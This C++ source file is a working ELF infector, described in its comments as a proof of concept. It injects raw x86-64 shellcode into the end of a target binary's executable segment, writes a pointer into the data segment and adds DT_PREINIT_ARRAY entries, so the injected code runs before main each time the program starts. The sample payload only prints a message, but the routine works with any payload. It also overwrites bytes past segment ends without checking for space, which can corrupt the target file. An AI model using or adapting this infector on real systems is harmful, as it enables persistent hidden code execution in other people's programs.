#include <iostream>
#include <fstream>
#include <elf.h>
#include <cstring>

using namespace std;

#define MAX_DYN 256
#define MAX_PHDR 32


struct ELF{
    fstream file;
    Elf64_Ehdr ehdr;
    Elf64_Phdr phdr[MAX_PHDR];

    Elf64_Phdr *rx_seg; 
    Elf64_Phdr *rw_seg;
    Elf64_Phdr *dyn_seg;
};

struct PayloadInfo
{
    uint64_t virtual_address;
    uint64_t file_offset;
};
//Payloaddddd...
unsigned char payload[] = {
    0x48,0xc7,0xc0,0x01,0x00,0x00,0x00,
    0x48,0xc7,0xc7,0x01,0x00,0x00,0x00,
    0x48,0x8d,0x35,0x0a,0x00,0x00,0x00,
    0x48,0xc7,0xc2,0x0f,0x00,0x00,0x00,
    0x0f,0x05,
    0xc3,
    '[','P','R','E','I','N','I','T',']',' ',
    'r','a','n','!','\n'
};
size_t payload_size = sizeof(payload);

//gonna read ELF header...
void read_elf_header(ELF &elf)
{
    elf.file.seekg(0);
    elf.file.read((char*)&elf.ehdr,sizeof(Elf64_Ehdr));

    if(memcmp(elf.ehdr.e_ident, ELFMAG, 4)!=0)
    {
        cout << "neowt ELF Byee!!\n";
        exit(1);
    }
}

//reading all the program headerr...
void read_program_header(ELF &elf)
{
    elf.file.seekg(elf.ehdr.e_phoff);
    
    elf.file.read((char*)elf.phdr,elf.ehdr.e_phnum *sizeof(Elf64_Phdr));
}

void save_program_headers(ELF &elf)
{
    elf.file.seekp(elf.ehdr.e_phoff);

    elf.file.write((char*)elf.phdr,elf.ehdr.e_phnum *sizeof(Elf64_Phdr));
}

//Gonna locte our RW RX and dynamic segments...
void locate_segments(ELF &elf)
{
    elf.rx_seg = nullptr;
    elf.rw_seg = nullptr;
    elf.dyn_seg = nullptr;

    for(int i = 0; i<elf.ehdr.e_phnum;i++)
    {
        if(elf.phdr[i].p_type == PT_LOAD)
        {
            if(elf.phdr[i].p_flags == (PF_R|PF_X)) //For the execute segment where payload will go...
                elf.rx_seg = &elf.phdr[i];

            if(elf.phdr[i].p_flags == (PF_R|PF_W))//For the data segment where pointer will go..
                elf.rw_seg = &elf.phdr[i];    
        }

        if(elf.phdr[i].p_type == PT_DYNAMIC)//For dynamic segment
            elf.dyn_seg = &elf.phdr[i];
    }

    if(!elf.rx_seg || !elf.rw_seg || !elf.dyn_seg)
    {
        cout << "Missing required segments\n";
        exit(1);
    }
}


//inejcting payload in RX segment we located...
PayloadInfo inject_payload(ELF &elf)
{
    PayloadInfo info;

    info.file_offset = elf.rx_seg->p_offset + elf.rx_seg->p_filesz;
    info.virtual_address = elf.rx_seg->p_vaddr + (info.file_offset - elf.rx_seg->p_offset);
    
    elf.rx_seg->p_filesz += payload_size;
    elf.rx_seg->p_memsz += payload_size;

    save_program_headers(elf);

    elf.file.seekp(info.file_offset);
    elf.file.write((char*)payload,payload_size);

    return info;
}

//Adding pointer of payload in RW segment...
uint64_t align_up(uint64_t x, uint64_t align)
{
    return (x + align - 1) & ~(align - 1);
}

uint64_t write_pointer(ELF &elf, uint64_t payload_vaddr)
{
    uint64_t pointer_vaddr =
        elf.rw_seg->p_vaddr + elf.rw_seg->p_filesz;

    uint64_t pointer_file_offset =
        elf.rw_seg->p_offset + elf.rw_seg->p_filesz;

    elf.file.seekp(pointer_file_offset);
    elf.file.write((char*)&payload_vaddr, 8);

    elf.rw_seg->p_filesz += 8;

    if (elf.rw_seg->p_memsz < elf.rw_seg->p_filesz)
        elf.rw_seg->p_memsz = elf.rw_seg->p_filesz;

    save_program_headers(elf);

    return pointer_vaddr;
}



//MVP of our POC
void add_preinit_array(ELF &elf, uint64_t pointer_vaddr)
{
    Elf64_Dyn dyn[MAX_DYN];

    elf.file.seekg(elf.dyn_seg->p_offset);
    elf.file.read((char*)dyn, elf.dyn_seg->p_filesz);

    int entries = elf.dyn_seg->p_filesz/sizeof(Elf64_Dyn);
    
    int null_index = 0;

    while(dyn[null_index].d_tag != DT_NULL)
        null_index++;

    //insert PREINIT_ARRAY
    dyn[null_index].d_tag = DT_PREINIT_ARRAY;
    dyn[null_index].d_un.d_ptr = pointer_vaddr;

    //insert PREINIT_ARRAYSZ
    dyn[null_index + 1].d_tag = DT_PREINIT_ARRAYSZ;
    dyn[null_index + 1].d_un.d_val = 8;

    //Restore null
    dyn[null_index+2].d_tag = DT_NULL;
    dyn[null_index+2].d_un.d_val = 0;

    elf.dyn_seg->p_filesz += 2*sizeof(Elf64_Dyn);
    elf.dyn_seg->p_memsz  += 2*sizeof(Elf64_Dyn);

    save_program_headers(elf);

    elf.file.seekp(elf.dyn_seg->p_offset);
    elf.file.write((char*)dyn, elf.dyn_seg->p_filesz);

}

void infect(const char *filename)
{
    ELF elf;

    elf.file.open(filename, ios::in | ios::out | ios::binary);

    read_elf_header(elf);
    read_program_header(elf);
    locate_segments(elf);

    PayloadInfo payload = inject_payload(elf); //Payload in RX segment...
    uint64_t pointer_vaddr = write_pointer(elf,payload.virtual_address); //Pointer of payload in RW segment...

    
    add_preinit_array(elf,pointer_vaddr);

    elf.file.close();
    cout << "Infection complete\n";

}

int main(int argc, char** argv)
{
    if(argc!=2)
    {
        cout << "Usage: ./infector <elf>\n";
        return 1;
    }

    infect(argv[1]);
}